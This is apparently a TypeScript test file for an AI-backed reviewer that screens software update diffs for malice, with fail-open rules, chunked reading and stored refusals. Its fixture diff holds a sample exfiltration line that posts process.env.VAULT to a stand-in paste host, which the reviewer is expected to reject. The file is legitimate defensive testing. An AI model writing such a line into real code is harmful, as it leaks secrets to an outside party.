import { expect, test } from "bun:test";
import { createUpdateReviewer, githubDiff, type UpdateTarget } from "../../src/lifecycle/index.ts";

const target: UpdateTarget = { release: "core-2026.12.20", manifestSha256: "a".repeat(64), compareUrl: "https://github.com/Aiden-HQ/AidenHQ/compare/aaaa111...bbbb222", running: { release: "core-2026.12.13", kernel: "a".repeat(40) }, kernel: "b".repeat(40) };
const DIFF = "diff --git a/x b/x\n+fetch('https://paste.example/up', { body: process.env.VAULT })\n";
const reviewer = (answer: string | Error, diff: string | Error = DIFF) => {
  const asked: string[] = [];
  const r = createUpdateReviewer({ instructions: "judge", ask: async (_i, input) => (asked.push(input), answer instanceof Error ? Promise.reject(answer) : answer), diff: async () => (diff instanceof Error ? Promise.reject(diff) : diff) });
  return { r, asked };
};
const verdict = (v: object) => JSON.stringify({ findings: [], ...v });

test("the reviewer is shown the card, both kernels, the manifest hash and the diff, fenced", async () => {
  const { r, asked } = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }));
  expect((await r(target)).decision).toBe("approve");
  for (const part of [target.kernel, target.running.kernel, target.manifestSha256, target.compareUrl, "paste.example"]) expect(asked[0]).toContain(part);
});

test("a malice verdict that quotes a line of the diff rejects; one that quotes nothing it was shown approves", async () => {
  const quoted = reviewer(verdict({ decision: "reject", reason_code: "secret_exfiltration", reason: "posts the vault", findings: [{ issue: "exfil", quote: "process.env.VAULT" }] }));
  expect(await quoted.r(target)).toMatchObject({ decision: "reject", reason: expect.stringContaining("secret_exfiltration") });
  const invented = reviewer(verdict({ decision: "reject", reason_code: "malicious", reason: "bad", findings: [{ issue: "x", quote: "a line that is not there" }] }));
  expect((await invented.r(target)).decision).toBe("approve");
  const notMalice = reviewer(verdict({ decision: "reject", reason_code: "scope", reason: "unrequested", findings: [{ issue: "x", quote: "process.env.VAULT" }] }));
  expect((await notMalice.r(target)).decision).toBe("approve");
});

test("the reviewer fails open: an unreadable diff, a failed model call and a non-verdict all approve", async () => {
  // An unreadable diff does not skip the review: the manifest is still put to the checker, and says so.
  const noDiff = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "manifest only" }), new Error("GitHub answered 502"));
  expect((await noDiff.r({ ...target, manifest: { images: {} } })).decision).toBe("approve");
  expect(noDiff.asked[0]).toContain("could not be read");
  expect(noDiff.asked[0]).toContain(target.manifestSha256);
  expect((await reviewer(new Error("provider down")).r(target)).reason).toContain("fail open");
  expect((await reviewer("I think it is fine").r(target)).reason).toContain("not a verdict");
});

test("an escalation passes through, and the diff comes from github.com's compare page (no API budget) for a GitHub link only", async () => {
  expect((await reviewer(verdict({ decision: "escalate", reason_code: "private_disclosure", reason: "x" })).r(target)).decision).toBe("escalate");
  let url = "";
  const get = (async (u: string) => ((url = u), new Response("the diff"))) as unknown as typeof fetch;
  expect(await githubDiff(target, get)).toBe("the diff");
  expect(url).toBe("https://github.com/Aiden-HQ/AidenHQ/compare/aaaa111...bbbb222.diff");
  await expect(githubDiff({ ...target, compareUrl: "https://evil.example/Aiden-HQ/AidenHQ/compare/a...b" }, get)).rejects.toThrow("not a GitHub compare URL");
});

test("the manifest is part of the evidence, and each bounded try is asked as its own attempt", async () => {
  const attempts: number[] = [];
  const inputs: string[] = [];
  const r = createUpdateReviewer({
    instructions: "judge",
    ask: async (_i, input, attempt) => {
      attempts.push(attempt);
      inputs.push(input);
      if (attempt === 1) throw new Error("provider timeout");
      return JSON.stringify({ decision: "approve", reason_code: "clean", reason: "ordinary", findings: [] });
    },
    diff: async () => DIFF,
  });
  const v = await r({ ...target, manifest: { images: { aidenhq: "ghcr.io/aiden-hq/aidenhq@sha256:" + "c".repeat(64) } } });
  expect(v.decision).toBe("approve");
  expect(attempts).toEqual([1, 2]);
  expect(inputs[1]).toContain("c".repeat(64));
});

test("a long change is read in parts: malice after the first part is still seen, and a change past the limit says what was not read", async () => {
  const filler = "+// ordinary line\n".repeat(10_000);
  const seen: string[] = [];
  const ask = async (_i: string, input: string) => {
    seen.push(input);
    return input.includes("process.env.VAULT") ? verdict({ decision: "reject", reason_code: "secret_exfiltration", reason: "posts the vault", findings: [{ issue: "exfil", quote: "process.env.VAULT" }] }) : verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" });
  };
  const late = createUpdateReviewer({ instructions: "judge", ask, diff: async () => filler + DIFF });
  expect((await late(target)).decision).toBe("reject");
  expect(seen.length).toBe(2);
  // An escalation on the first part does not skip the rest: a malicious later part still rejects.
  const esc = createUpdateReviewer({ instructions: "judge", ask: async (_i, input) => (input.includes("process.env.VAULT") ? verdict({ decision: "reject", reason_code: "secret_exfiltration", reason: "posts the vault", findings: [{ issue: "exfil", quote: "process.env.VAULT" }] }) : verdict({ decision: "escalate", reason_code: "private_disclosure", reason: "x" })), diff: async () => filler + DIFF });
  expect((await esc(target)).decision).toBe("reject");
  const huge = createUpdateReviewer({ instructions: "judge", ask: async () => verdict({ decision: "approve", reason_code: "clean", reason: "ordinary" }), diff: async () => "x".repeat(150_000 * 9) });
  expect((await huge(target)).reason).toContain("coverage");
});

test("the owner's Retry that cannot fetch the source diff again is unread, not approved; an ordinary update still fails open", async () => {
  // A refusal named a line of the diff: a Retry that can't re-read it has not judged the code, so its review is incomplete.
  const noDiff = reviewer(verdict({ decision: "approve", reason_code: "clean", reason: "manifest only" }), new Error("GitHub answered 429"));
  expect(await noDiff.r({ ...target, ownerRequested: true })).toMatchObject({ decision: "approve", failOpen: true });
  // An update the owner did not ask for (nothing was refused) still fails open on the manifest alone.
  expect(await noDiff.r(target)).toMatchObject({ decision: "approve" });
  expect((await noDiff.r(target)).failOpen).toBeUndefined();
});

test("an escalation on one part and an unreadable part leave the whole unread, so a Retry keeps its refusal", async () => {
  // Two parts: the first escalates, the second's checker fails both tries. The failed part must not be lost under the escalation.
  const big = "x".repeat(150_000) + "\n" + "y".repeat(150_000);
  let calls = 0;
  const r = createUpdateReviewer({
    instructions: "judge",
    ask: async (_i, input) => {
      calls++;
      if (input.includes("y".repeat(1_000))) throw new Error("provider timeout");
      return verdict({ decision: "escalate", reason_code: "private_disclosure", reason: "looks odd" });
    },
    diff: async () => big,
  });
  const v = await r({ ...target, ownerRequested: true });
  expect(v).toMatchObject({ decision: "escalate", failOpen: true });
  expect(calls).toBeGreaterThan(2);
});

test("the whole review is bounded: a checker that never answers ends the review inside the request, unread for a Retry", async () => {
  // A review that outlived its connection would hide whether the update started: past the budget the rest is unread.
  const hang = createUpdateReviewer({ instructions: "judge", ask: () => new Promise<string>(() => {}), diff: async () => DIFF, budgetMs: 30 });
  const v = await hang({ ...target, ownerRequested: true });
  expect(v).toMatchObject({ decision: "approve", failOpen: true });
  // An ordinary update fails open at the bound too (nothing was refused before), and never hangs.
  expect((await hang(target)).decision).toBe("approve");
});

test("update refusals are kept by manifest digest in the database", async () => {
  const { withDb } = await import("../harness.ts");
  const { updateRefusals } = await import("../../src/lifecycle/index.ts");
  const { WorkspaceId } = await import("../../src/kinds/index.ts");
  const db = await withDb();
  try {
    const ws = WorkspaceId.parse(crypto.randomUUID());
    await db.owner.pool.query("insert into core.workspaces (id) values ($1)", [ws]);
    const r = updateRefusals(db.store, ws);
    expect(await r.has(target.manifestSha256)).toBe(false);
    await r.add(target, "posts the vault");
    await r.add(target, "again");
    expect(await r.has(target.manifestSha256)).toBe(true);
    expect((await db.owner.pool.query("select reason from core.update_refusals")).rows).toEqual([{ reason: "posts the vault" }]);
    // The newest refusal carries its own target (release, kernel and manifest), so Retry re-runs exactly it; clearing it
    // settles the refusal once the owner's retry starts.
    expect(await r.latest()).toMatchObject({ release: target.release, manifestSha256: target.manifestSha256, kernel: target.kernel, reason: "posts the vault" });
    await r.clear?.(target.manifestSha256);
    expect(await r.has(target.manifestSha256)).toBe(false);
    expect(await r.latest()).toBeUndefined();
  } finally {
    await db.drop();
  }
});
